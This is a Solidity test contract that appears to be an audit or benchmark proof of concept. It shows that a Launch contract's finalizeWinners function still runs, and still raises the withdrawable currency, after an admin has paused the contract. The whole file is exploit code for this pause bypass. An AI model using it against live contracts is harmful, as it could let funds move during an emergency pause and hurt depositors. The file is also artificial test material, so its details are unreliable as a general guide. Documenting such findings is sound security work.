// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_607_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _setupLaunchGroup();
        _participateUser1();

        vm.prank(admin.addr);
        launch.pause();

        // Ensure the harness/test contract can call finalizeWinners regardless of how _bypass forwards.
        vm.prank(admin.addr);
        launch.grantRole(OPERATOR_ROLE, address(this));

        bytes32[] memory winners = new bytes32[](1);
        winners[0] = testLaunchParticipationId;

        uint256 beforeWithdrawable = launch.getWithdrawableAmountByCurrency(address(currency));

        vm.prank(operator);
        bool ok = _bypass(
            "finalizeWinners while paused",
            address(launch),
            abi.encodeCall(Launch.finalizeWinners, (testLaunchGroupId, winners))
        );
        assertTrue(ok, "finalizeWinners should succeed while paused");

        ParticipationInfo memory info = launch.getParticipationInfo(testLaunchParticipationId);
        assertTrue(info.isFinalized, "winner should be finalized while paused");
        uint256 afterWithdrawable = launch.getWithdrawableAmountByCurrency(address(currency));
        assertGt(afterWithdrawable, beforeWithdrawable, "withdrawable amount should increase while paused");
    }

    function _participateUser1() private {
        ParticipationRequest memory request = _createParticipationRequest();
        bytes memory sig = _signRequest(abi.encode(request));
        uint256 amount = _getCurrencyAmount(request.launchGroupId, request.currency, request.tokenAmount);
        vm.startPrank(user1);
        currency.approve(address(launch), amount);
        launch.participate(request, sig);
        vm.stopPrank();
    }
}
